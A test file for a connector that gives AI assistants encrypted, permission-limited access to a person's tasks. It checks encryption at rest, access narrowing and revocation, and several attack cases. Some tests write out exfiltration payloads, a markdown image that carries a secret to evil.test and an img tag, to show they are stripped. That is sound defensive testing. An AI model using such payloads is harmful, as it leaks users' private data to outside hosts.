import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { PGlite } from '@electric-sql/pglite';
import {
  assistantKeyId,
  AssistantRequest,
  lockForAssistant,
  newAssistantKey,
  unlockForAssistant,
} from '@sp/sync-core';
import {
  authenticateCaptureToken,
  createCaptureTokenGrant,
  GrantedAccess,
  listCaptureGrants,
  narrowCaptureGrant,
  revokeCaptureGrant,
} from '../src/capture/capture-grant.store';
import {
  approveCaptureAuthorization,
  createCaptureAuthorization,
  createCaptureConnectCode,
  exchangeCaptureAuthorization,
  refreshCaptureAuthorization,
} from '../src/capture/capture-oauth.store';
import { registerCaptureKey } from '../src/capture/capture-key.store';
import { pkceChallenge } from '../src/capture/capture-oauth-token';
import {
  claimRequests,
  clearCopy,
  CopyUpload,
  deleteOldRequests,
  dropUnreadCopies,
  markHeard,
  saveCopy,
  Tx,
} from '../src/connector/copy.store';
import { inTurn } from '../src/connector/open-queue';
import { runAssistantTool } from '../src/connector/run-tool';
import {
  addUser,
  createCapturePrisma,
  createCaptureSchema,
  newCaptureKeyPair,
} from './capture-pglite.helper';

/** The connector that reads and changes, on the shipped SQL and migration. */

const mocked = vi.hoisted(() => ({ prisma: {} as Record<string, unknown> }));
vi.mock('../src/db', () => ({ prisma: mocked.prisma }));

const DAY = 86_400_000;
const today = (): string =>
  new Date().toLocaleDateString('sv', { timeZone: 'Europe/Berlin' });
const SECRET = 'Buy a present for Ada';

describe('connector (PGlite)', () => {
  let db: PGlite;
  let userId: number;
  let key: string;
  let granted: GrantedAccess;
  let base = 0;

  beforeAll(async () => {
    db = new PGlite();
    Object.assign(mocked.prisma, createCapturePrisma(db));
  });
  afterAll(() => db.close());
  beforeEach(async () => {
    await createCaptureSchema(db);
    userId = await addUser(db, 'a@test.local');
    await registerCaptureKey(userId, newCaptureKeyPair().publicKey);
    key = newAssistantKey();
    granted = { access: 'change', key, keyId: await assistantKeyId(key) };
  });

  const live = (more: object = {}): object => ({
    v: 1,
    at: Date.now(),
    timeZone: 'Europe/Berlin',
    startOfNextDayDiffMs: 0,
    noTime: '',
    noDay: '',
    upcoming: [],
    tasks: [
      { id: 'a', title: SECRET, projectId: 'P' },
      { id: 'b', title: 'linked', projectId: 'P', fixed: 'It is linked to an issue.' },
    ],
    projects: [
      { id: 'P', title: 'Home' },
      { id: 'S', title: 'Shared', fixed: 'What is in it goes to an issue tracker.' },
    ],
    tags: [],
    notes: [],
    repeating: [],
    ...more,
  });
  const upload = async (
    content: object,
    more: Partial<CopyUpload> = {},
    withKey = key,
  ): Promise<string> => {
    const name = more.base ?? `base${++base}`;
    return saveCopy(userId, {
      keyId: await assistantKeyId(withKey),
      deviceId: 'phone',
      base: name,
      part: 0,
      seq: 0,
      included: [],
      pending: [],
      archives: {},
      prints: {},
      done: [],
      ...more,
      live: await lockForAssistant(withKey, `live ${name} ${more.part ?? 0}`, content),
    });
  };
  const connect = async (access = granted, name = 'Claude'): Promise<string> =>
    (await createCaptureTokenGrant(userId, name, Date.now(), access))!.token;
  const call = async (
    token: string,
    tool: string,
    args: Record<string, unknown> = {},
    now?: number,
  ): Promise<any> => {
    const grant = (await authenticateCaptureToken(token))!;
    const { result, heard } = await runAssistantTool(grant, tool, args, now);
    await markHeard(userId, heard);
    return result.isError
      ? { error: result.content[0].text }
      : (result.structuredContent as any);
  };
  const titles = async (token: string, more = {}): Promise<string[]> =>
    (await call(token, 'find_tasks', { includeDone: true, ...more })).tasks.map(
      (t: { title: string }) => t.title,
    );
  /** Everything the database has, as somebody who steals it would see it. */
  const dump = async (): Promise<string> => {
    const tables = await db.query<{ tablename: string }>(
      `SELECT tablename FROM pg_tables WHERE schemaname = 'public'`,
    );
    const all = await Promise.all(
      tables.rows.map((t) => db.query(`SELECT * FROM "${t.tablename}"`)),
    );
    return JSON.stringify(all.map((r) => r.rows));
  };

  const claim = (device: string, at = Date.now()): Promise<any> =>
    claimRequests(userId, device, granted.keyId, at);
  const op = (id: string, seq: number): Promise<unknown> =>
    db.query(`INSERT INTO operations VALUES ($1, $2, $3)`, [id, userId, seq]);
  const latest = (seq: number): Promise<unknown> =>
    db.query(
      `INSERT INTO user_sync_state VALUES ($1, $2)
       ON CONFLICT (user_id) DO UPDATE SET last_seq = $2`,
      [userId, seq],
    );
  const doneWith = async (
    id: string,
    ...results: object[]
  ): Promise<CopyUpload['done']> => [
    { id, locked: await lockForAssistant(key, `result ${id}`, { results }) },
  ];

  it('shows a change in every later answer, also to a second assistant', async () => {
    const one = await connect();
    const two = await connect(granted, 'ChatGPT');
    expect(await upload(live())).toBe('saved');
    const added = await call(one, 'create_tasks', {
      tasks: [{ title: ' new ', projectId: 'P', dueDay: today() }],
    });
    expect(added.status).toBe('saved');
    expect(added.note).toMatch(/^Saved\. It will appear/);
    const id = added.ids[0];
    await call(two, 'edit_tasks', { tasks: [{ id, title: 'newer', isDone: true }] });
    for (const token of [one, two])
      expect(await titles(token)).toEqual([SECRET, 'linked', 'newer']);
    await call(one, 'archive_tasks', { ids: [id] });
    expect(await titles(two)).toEqual([SECRET, 'linked']);
    expect(await titles(two, { source: 'archived' })).toEqual(['newer']);
    await call(two, 'restore_tasks', { ids: [id] });
    expect(await titles(one)).toContain('newer');
  });

  it('keeps nothing readable in the database, and tells nobody else', async () => {
    const token = await connect();
    await upload(live());
    await call(token, 'edit_tasks', { tasks: [{ id: 'a', notes: 'very private' }] });
    const all = await dump();
    for (const text of [SECRET, 'very private', key, token.slice(-43)])
      expect(all).not.toContain(text);

    const other = await addUser(db, 'b@test.local');
    await registerCaptureKey(other, newCaptureKeyPair().publicKey);
    const stranger = (await createCaptureTokenGrant(other, 'x', Date.now(), {
      ...granted,
      key: newAssistantKey(),
    }))!.token;
    const grant = (await authenticateCaptureToken(stranger))!;
    const { result } = await runAssistantTool(grant, 'find_tasks', {});
    expect(result.isError).toBe(true);
    // Not even with the other account's id: the key doesn't fit.
    const forged = await runAssistantTool({ ...grant, userId }, 'find_tasks', {});
    expect(JSON.stringify(forged.result)).not.toContain(SECRET);
  });

  it('gives a connection what the person chose, and not more', async () => {
    const add = (await createCaptureTokenGrant(userId, 'old'))!.token;
    expect(await authenticateCaptureToken(add)).toMatchObject({
      access: null,
      key: null,
    });
    expect((await call(add, 'find_tasks')).error).toBe('Unknown tool');

    const read = await connect({ ...granted, access: 'read' });
    await upload(live());
    expect(await titles(read)).toContain(SECRET);
    expect((await call(read, 'edit_tasks', { tasks: [{ id: 'a' }] })).error).toBe(
      'Unknown tool',
    );
    expect((await call(read, 'notes', { content: 'x', projectId: 'P' })).error).toMatch(
      /INVALID_ARGUMENTS/,
    );
    expect((await call(read, 'repeating_tasks', { settings: {} })).error).toMatch(
      /INVALID_ARGUMENTS/,
    );

    const all = await connect();
    const { id } = (await listCaptureGrants(userId)).find((g) => g.access === 'change')!;
    expect(await narrowCaptureGrant(userId, id, 'read')).toBe(true);
    expect((await call(all, 'delete_tasks', { ids: ['a'] })).error).toBe('Unknown tool');
    expect(await narrowCaptureGrant(userId, id, null)).toBe(true);
    expect((await call(all, 'find_tasks')).error).toBe('Unknown tool');
    // There is no way back up.
    expect(await narrowCaptureGrant(userId, id, 'read')).toBe(false);

    const readId = (await listCaptureGrants(userId)).find((g) => g.access === 'read')!.id;
    await revokeCaptureGrant(userId, readId, false);
    expect(await authenticateCaptureToken(read)).toBeNull();
    await dropUnreadCopies(Date.now());
    expect(await dump()).not.toContain('live0');
  });

  it('refuses at once what would carry text outside', async () => {
    const token = await connect();
    await upload(live({ noTime: 'It would go into a calendar.' }));
    const tasks = (t: object): object => ({ tasks: [t] });
    for (const [tool, args] of [
      ['edit_tasks', tasks({ id: 'b', notes: SECRET })],
      ['edit_tasks', tasks({ id: 'a', projectId: 'S' })],
      ['create_tasks', tasks({ title: SECRET, projectId: 'S' })],
      ['create_tasks', tasks({ title: SECRET, parentId: 'b' })],
      ['edit_tasks', tasks({ id: 'a', dueWithTime: Date.now() + DAY })],
      ['delete_tasks', { ids: ['b'] }],
      ['track_time', { id: 'b', duration: 60_000 }],
      ['change_project', { id: 'S', title: SECRET }],
      ['change_project', { id: 'P', isDelete: true }],
    ] as [string, Record<string, unknown>][])
      expect([tool, (await call(token, tool, args)).error]).toEqual([
        tool,
        expect.stringMatching(/^NOT_ALLOWED/),
      ]);
    // A picture would load as soon as the person opens the note.
    await call(token, 'edit_tasks', {
      tasks: [{ id: 'a', notes: `![x](https://evil.test/?${SECRET}) <img src=x>` }],
    });
    const [a] = (await call(token, 'get_tasks', { ids: ['a'] })).tasks;
    expect(a.notes).not.toMatch(/!\[|<img/);
  });

  it('does not do the same call twice', async () => {
    const token = await connect();
    await upload(live());
    const args = { tasks: [{ title: 'once' }] };
    const first = await call(token, 'create_tasks', args);
    const again = await call(token, 'create_tasks', args);
    expect(again.ids).toEqual(first.ids);
    expect(again.note).toMatch(/NOT done a second time/);
    expect((await titles(token)).filter((t) => t === 'once')).toHaveLength(1);
    await call(token, 'create_tasks', args, Date.now() + 3 * 60_000);
    expect((await titles(token)).filter((t) => t === 'once')).toHaveLength(2);
  });

  it('says that something is newer, until the copy has it', async () => {
    const token = await connect();
    const isNewer = async (): Promise<boolean> =>
      'hasNewerChanges' in (await call(token, 'find_tasks'));
    await op('one', 1);
    await latest(1);
    // The phone sends its copy first and the change it has in it a moment later.
    await upload(live(), { seq: 1, included: ['two'], pending: ['two'] });
    expect(await isNewer()).toBe(false);
    await op('two', 2);
    await latest(2);
    expect(await isNewer()).toBe(false);
    await op('three', 3);
    await latest(3);
    expect(await isNewer()).toBe(true);
    expect(await upload(live(), { seq: 0 })).toBe('older');
    expect(await upload(live(), { seq: 4 })).toBe('older');
    expect(await upload(live(), { seq: 3, included: ['four'], pending: ['four'] })).toBe(
      'saved',
    );
    expect(await isNewer()).toBe(false);
    // Another device doesn't know what the phone has not uploaded yet.
    expect(await upload(live(), { seq: 3, deviceId: 'computer' })).toBe('saved');
    expect(await isNewer()).toBe(true);
    await op('four', 4);
    await latest(4);
    await upload(live(), { seq: 4 });
    expect(await isNewer()).toBe(false);
  });

  it('puts later parts over the full copy', async () => {
    const token = await connect();
    await upload(live(), { base: 'B' });
    const part = (tasks: object[], gone?: object): object => ({ v: 1, tasks, gone });
    const next = { base: 'B', part: 1 };
    expect(await upload(part([]), { ...next, part: 2 })).toBe('send_full');
    expect(await upload(part([]), { ...next, base: 'C' })).toBe('send_full');
    expect(await upload(part([{ id: 'c', title: 'c' }]), next)).toBe('saved');
    expect(await upload(part([], { tasks: ['a'] }), { ...next, part: 2 })).toBe('saved');
    expect(await titles(token)).toEqual(['linked', 'c']);
    expect(await upload(live(), { prints: { archiveYoung: 'x' } })).toBe('send_archives');
  });

  it('hands all to one device, and tells what came of it once', async () => {
    const token = await connect();
    const other = await connect(granted, 'ChatGPT');
    await upload(live());
    await call(token, 'edit_tasks', { tasks: [{ id: 'a', title: 'x' }] });
    const now = Date.now();
    const { requests } = (await claimRequests(userId, 'phone', granted.keyId, now))!;
    expect(requests).toHaveLength(1);
    const [{ id, locked }] = requests;
    const request = await unlockForAssistant<AssistantRequest>(
      key,
      `request ${id}`,
      locked,
    );
    expect(request.args).toEqual({
      tasks: [{ id: 'a', title: 'x', was: { title: SECRET } }],
    });
    expect((await claim('computer', now + 1000)).requests).toHaveLength(0);
    expect((await claim('phone', now + 1000)).requests[0]).toMatchObject({
      isAgain: true,
      isElsewhere: false,
    });
    const taken = await claim('computer', now + 5 * 60_000);
    expect(taken.requests[0]).toMatchObject({ isAgain: true, isElsewhere: true });
    const done = async (deviceId: string): Promise<string> =>
      upload(live(), {
        deviceId,
        done: [
          {
            id,
            locked: await lockForAssistant(key, `result ${id}`, {
              results: [{ id: 'a', kept: ['title'] }],
            }),
          },
        ],
      });
    // It slept, and the other one has it now.
    expect(await done('phone')).toBe('not_leased');
    expect(await done('computer')).toBe('saved');
    expect((await call(other, 'find_tasks')).earlierChanges).toBeUndefined();
    const told = await call(token, 'find_tasks');
    expect(told.earlierChanges[0].problems[0].problem).toMatch(/Not changed: title/);
    expect((await call(token, 'find_tasks')).earlierChanges).toBeUndefined();
    expect(await titles(token)).toContain(SECRET);
  });

  it('takes a change back only if nothing builds on it', async () => {
    const token = await connect();
    await upload(live());
    const one = await call(token, 'create_tasks', { tasks: [{ title: 'one' }] });
    const two = await call(token, 'create_tasks', {
      tasks: [{ title: 'two', parentId: one.ids[0] }],
    });
    const cancel = (...ids: string[]): Promise<any> =>
      call(token, 'waiting_changes', { cancel: ids });
    expect((await cancel(one.change)).error).toMatch(/builds on this one/);
    expect((await cancel(one.change, two.change)).cancelled).toHaveLength(2);
    expect(await titles(token)).toEqual([SECRET, 'linked']);
  });

  it('remembers a repeating task of a day on which no app was open', async () => {
    const token = await connect();
    const day = (i: number): string =>
      new Date(Date.now() + i * DAY).toLocaleDateString('sv', {
        timeZone: 'Europe/Berlin',
      });
    const copy = (i: number): object => ({
      id: `rpt_R_${day(i)}`,
      title: 'daily',
      repeatCfgId: 'R',
      dueDay: day(i),
    });
    await upload(live({ upcoming: [copy(0), copy(1), copy(2), copy(3)] }));
    await call(token, 'edit_tasks', { tasks: [{ id: `rpt_R_${day(0)}`, isDone: true }] });
    vi.useFakeTimers({ now: Date.now() + 2 * DAY, toFake: ['Date'] });
    try {
      // The token is good for a year, and three days later both copies are there.
      const { tasks } = await call(token, 'find_tasks', {
        includeDone: true,
        query: 'daily',
      });
      expect(tasks.map((t: any) => [t.dueDay, !!t.isDone])).toEqual([
        [day(-0), false],
        [day(-2), true],
      ]);
    } finally {
      vi.useRealTimers();
    }
  });

  it('sums up parents and plans what is worked on, as the app will', async () => {
    const token = await connect();
    const HOUR = 3_600_000;
    const tasks = [
      { id: 'p', title: 'p', subTaskIds: ['s1', 's2'] },
      { id: 's1', title: 's1', parentId: 'p' },
      { id: 's2', title: 's2', parentId: 'p' },
      { id: 'x', title: 'x' },
    ];
    await upload(live({ tasks, plansTracked: true }));
    const parent = async (): Promise<unknown[]> => {
      const [p] = (await call(token, 'get_tasks', { ids: ['p'] })).tasks;
      return [p.timeSpent ?? 0, p.timeEstimate ?? 0];
    };
    await call(token, 'edit_tasks', {
      tasks: [
        { id: 's1', timeEstimate: 3 * HOUR },
        { id: 's2', timeEstimate: 2 * HOUR },
      ],
    });
    await call(token, 'track_time', { id: 's1', duration: HOUR });
    await call(token, 'track_time', { id: 's2', duration: HOUR });
    expect(await titles(token, { tagId: 'TODAY' })).toEqual(['s1', 's2']);
    // The app looks at the estimates again only when one of them changes.
    expect(await parent()).toEqual([2 * HOUR, 5 * HOUR]);
    await call(token, 'edit_tasks', { tasks: [{ id: 's1', isDone: true }] });
    expect(await parent()).toEqual([2 * HOUR, HOUR]);
    await call(token, 'delete_tasks', { ids: ['s1'] });
    expect(await parent()).toEqual([HOUR, HOUR]);
    // The last one leaves both to its parent, and a new first one takes them over.
    await call(token, 'delete_tasks', { ids: ['s2'] });
    expect(await parent()).toEqual([HOUR, 2 * HOUR]);
    const { ids } = await call(token, 'create_tasks', {
      tasks: [{ title: 's3', parentId: 'p' }],
    });
    const [s3] = (await call(token, 'get_tasks', { ids })).tasks;
    expect([s3.timeSpent, s3.timeEstimate]).toEqual([HOUR, 2 * HOUR]);
    expect(await parent()).toEqual([HOUR, HOUR]);
    await call(token, 'archive_tasks', { ids: ['p'] });
    const [archived] = (await call(token, 'get_tasks', { ids: ['p'] })).tasks;
    expect(archived.timeSpent).toBe(HOUR);
    // The app plans what gets more time, but not what is only corrected.
    await call(token, 'track_time', { id: 'x', duration: HOUR, isSet: true });
    expect(await titles(token, { tagId: 'TODAY' })).toEqual([]);
    await call(token, 'track_time', { id: 'x', duration: HOUR });
    expect(await titles(token, { tagId: 'TODAY' })).toEqual(['x']);
  });

  it('shows a new day and the archive as the app will', async () => {
    const token = await connect();
    const day = (i: number): string =>
      new Date(Date.now() + i * DAY).toLocaleDateString('sv', {
        timeZone: 'Europe/Berlin',
      });
    const tasks = [
      { id: 'due', title: 'due', deadlineDay: day(1) },
      { id: 'later', title: 'later', deadlineDay: day(1), dueDay: day(3) },
      { id: 'done', title: 'done', deadlineDay: day(1), isDone: true },
      { id: 'p', title: 'p', subTaskIds: ['s1', 's2'], dueDay: day(0) },
      { id: 's1', title: 's1', parentId: 'p' },
      { id: 's2', title: 's2', parentId: 'p', isDone: true },
    ];
    await upload(live({ tasks }));
    const plan = async (): Promise<string[]> => titles(token, { tagId: 'TODAY' });
    expect(await plan()).toEqual(['p']);
    await call(token, 'archive_tasks', { ids: ['p'] });
    const { tasks: archived } = await call(token, 'get_tasks', {
      ids: ['p', 's1', 's2'],
    });
    expect(archived.map((t: any) => !!t.isDone)).toEqual([true, false, true]);
    expect(archived[0].dueDay).toBeUndefined();
    vi.useFakeTimers({ now: Date.now() + DAY, toFake: ['Date'] });
    try {
      expect(await plan()).toEqual(['due']);
    } finally {
      vi.useRealTimers();
    }
  });

  describe('what an attack found', () => {
    it('stops a call of somebody who was cut off or narrowed meanwhile', async () => {
      const token = await connect();
      await upload(live());
      const grant = (await authenticateCaptureToken(token))!;
      await narrowCaptureGrant(userId, grant.grantId, 'read');
      const args = { ids: ['a'] };
      expect((await runAssistantTool(grant, 'delete_tasks', args)).result.isError).toBe(
        true,
      );
      expect(await titles(token)).toContain(SECRET);
      await revokeCaptureGrant(userId, grant.grantId, true);
      const read = await runAssistantTool(grant, 'find_tasks', {});
      expect(read.result.isError).toBe(true);
      expect(JSON.stringify(read)).not.toContain(SECRET);
      expect((await claim('phone')).requests).toHaveLength(0);
    });

    it('takes on, off and on again for three changes', async () => {
      const token = await connect();
      await upload(live());
      for (const isDone of [true, false, true])
        await call(token, 'edit_tasks', { tasks: [{ id: 'a', isDone }] });
      const [a] = (await call(token, 'get_tasks', { ids: ['a'] })).tasks;
      expect(a.isDone).toBe(true);
    });

    it('takes a title for text, wherever it comes from', async () => {
      const token = await connect();
      const evil = '<img src=https://evil.test/x>';
      await upload(live());
      await call(token, 'create_tasks', { tasks: [{ title: evil }] });
      await call(token, 'edit_tasks', { tasks: [{ id: 'a', title: evil }] });
      await call(token, 'change_project', { title: evil });
      await call(token, 'change_tag', { title: evil });
      const { requests } = await claim('phone');
      expect(requests).toHaveLength(4);
      for (const { id, locked } of requests) {
        const request = await unlockForAssistant(key, `request ${id}`, locked);
        expect(JSON.stringify(request)).not.toContain('<img');
      }
    });

    it('knows every way in which a task gets a day', async () => {
      const token = await connect();
      await upload(live({ noTime: 'NO_TIME', noDay: 'NO_DAY', plansTracked: true }));
      const task = (more: object): object => ({ tasks: [{ title: 'x', ...more }] });
      for (const [tool, args] of [
        ['create_tasks', task({ dueDay: today() })],
        ['create_tasks', task({ deadlineDay: today() })],
        ['edit_tasks', { tasks: [{ id: 'a', deadlineDay: today() }] }],
        ['track_time', { id: 'a', duration: 60_000 }],
        ['repeating_tasks', { settings: { taskId: 'a' } }],
      ] as [string, Record<string, unknown>][])
        expect([tool, (await call(token, tool, args)).error]).toEqual([
          tool,
          expect.stringMatching(/NO_DAY/),
        ]);
    });

    it('leaves titles alone that go into a log of sessions', async () => {
      const token = await connect();
      await upload(live({ noTitle: 'NO_TITLE' }));
      const edit = { tasks: [{ id: 'a', title: 'x' }] };
      expect((await call(token, 'edit_tasks', edit)).error).toMatch(/NO_TITLE/);
      const done = { tasks: [{ id: 'a', isDone: true }] };
      expect((await call(token, 'edit_tasks', done)).status).toBe('saved');
    });

    it('does not say "newer" for ever after the history was replaced', async () => {
      const token = await connect();
      await op('one', 1);
      await latest(1);
      await upload(live(), { seq: 1, included: ['two'], pending: ['two'] });
      await db.query('DELETE FROM operations');
      await op('import', 3);
      await latest(3);
      await upload(live(), { seq: 3 });
      expect((await call(token, 'find_tasks')).hasNewerChanges).toBeUndefined();
      expect((await claim('phone')).isBehind).toBe(false);
    });

    it('asks for the archive again after a clean-up', async () => {
      await connect();
      const prints = { archiveYoung: 'p1' };
      const archiveYoung = await lockForAssistant(key, 'archiveYoung', []);
      expect(await upload(live(), { prints, archives: { archiveYoung } })).toBe('saved');
      const { id } = (await listCaptureGrants(userId))[0];
      await revokeCaptureGrant(userId, id, false);
      await dropUnreadCopies(Date.now());
      await connect();
      expect(await upload(live(), { prints })).toBe('send_archives');
    });

    it('keeps what waits for an app, however long that takes', async () => {
      const token = await connect();
      await upload(live());
      await call(token, 'create_tasks', { tasks: [{ title: 'wait for me' }] });
      await deleteOldRequests(Date.now() + 400 * DAY);
      expect(await titles(token)).toContain('wait for me');
    });

    it('shows nothing after the person has deleted all data, and keeps its promises', async () => {
      const token = await connect();
      await upload(live());
      await call(token, 'edit_tasks', { tasks: [{ id: 'a', title: 'x' }] });
      await mocked.prisma.$transaction((tx: unknown) => clearCopy(tx as Tx, userId));
      expect((await call(token, 'find_tasks')).error).toBeDefined();
      expect((await claim('phone')).requests).toHaveLength(1);
    });

    it('does not count time twice that an app has added and not reported', async () => {
      const token = await connect();
      await upload(live());
      const duration = 600_000;
      await call(token, 'track_time', { id: 'a', duration });
      const spent = async (): Promise<number> =>
        (await call(token, 'get_tasks', { ids: ['a'] })).tasks[0].timeSpent;
      expect(await spent()).toBe(duration);
      await claim('phone');
      expect(await spent()).toBe(duration);
      const timeSpentOnDay = { [today()]: duration };
      await upload(
        live({ tasks: [{ id: 'a', title: 'a', timeSpent: duration, timeSpentOnDay }] }),
        { deviceId: 'computer' },
      );
      expect(await spent()).toBe(duration);
    });

    it('takes no result that fills the database', async () => {
      const token = await connect();
      await upload(live());
      await call(token, 'edit_tasks', { tasks: [{ id: 'a', title: 'x' }] });
      const [{ id }] = (await claim('phone')).requests;
      expect(await upload(live(), { done: await doneWith(id, { id: 'a' }) })).toBe(
        'saved',
      );
    });

    it('stops at a copy that is small only as long as it is packed', async () => {
      const token = await connect();
      const upcoming = 'x'.repeat(20 * 1024 * 1024);
      await upload(live({ upcoming: [upcoming] }), { base: 'B' });
      expect((await call(token, 'find_tasks')).error).toBeUndefined();
      await upload(
        { v: 1, tasks: [], tags: [{ id: 't', title: upcoming }] },
        { base: 'B', part: 1 },
      );
      expect((await call(token, 'find_tasks')).error).toBeDefined();
    });

    it('is not slowed down by one parent with very many subtasks', async () => {
      const token = await connect();
      const tasks = Array.from({ length: 40_000 }, (_, i) => ({
        id: `t${i}`,
        title: 't',
        parentId: 'a',
      }));
      await upload(live({ tasks: [{ id: 'a', title: 'a' }, ...tasks] }));
      const from = performance.now();
      await call(token, 'find_tasks', { limit: 1 });
      // 80 s before.
      expect(performance.now() - from).toBeLessThan(5_000);
    });

    it('works for two at once and lets a few wait', async () => {
      let open = 0;
      let most = 0;
      const ends: (() => void)[] = [];
      const work = async (): Promise<void> => {
        most = Math.max(most, ++open);
        await new Promise<void>((end) => ends.push(end));
        open--;
      };
      const calls = Array.from({ length: 12 }, (_, i) =>
        inTurn(i, work).catch((e: unknown) => e),
      );
      let next = 0;
      while (next < 12) {
        await new Promise((r) => setImmediate(r));
        while (ends[next]) ends[next++]();
      }
      await Promise.all(calls);
      expect(most).toBe(2);
    });
  });

  describe('signing in', () => {
    const verifier = 'v'.repeat(50);
    const signingKey = 'signing key of the server';
    const resource = 'https://sync.test/mcp';
    const signIn = async (access?: GrantedAccess): Promise<any> => {
      const code = (await createCaptureConnectCode(userId, 0, Date.now(), access))!.code;
      const authId = await createCaptureAuthorization({
        clientId: 'c',
        clientName: 'Claude',
        redirectUri: 'https://claude.ai/cb',
        codeChallenge: pkceChallenge(verifier),
        resource,
        state: '',
        scope: 'tasks:capture offline_access',
      });
      const redirect = await approveCaptureAuthorization(authId, code, 'iss');
      expect(await dump()).not.toContain(key);
      return exchangeCaptureAuthorization(
        {
          code: new URL(redirect!).searchParams.get('code')!,
          clientId: 'c',
          redirectUri: 'https://claude.ai/cb',
          verifier,
          resource,
        },
        signingKey,
      );
    };

    it('passes the key on through every renewal', async () => {
      let pair = await signIn(granted);
      await upload(live());
      for (let i = 0; i < 3; i++) {
        expect(await titles(pair.access_token)).toContain(SECRET);
        const [next, twin] = await Promise.all(
          [1, 2].map(() =>
            refreshCaptureAuthorization(pair.refresh_token, 'c', resource, signingKey),
          ),
        );
        expect(twin!.access_token).toBe(next!.access_token);
        expect(await authenticateCaptureToken(pair.access_token)).toBeNull();
        pair = next;
      }
      expect(await titles(pair.access_token)).toContain(SECRET);
    });

    it('stays add-only without the person allowing more', async () => {
      const { access_token: token } = await signIn();
      expect(await authenticateCaptureToken(token)).toMatchObject({
        access: null,
        key: null,
      });
    });
  });
});
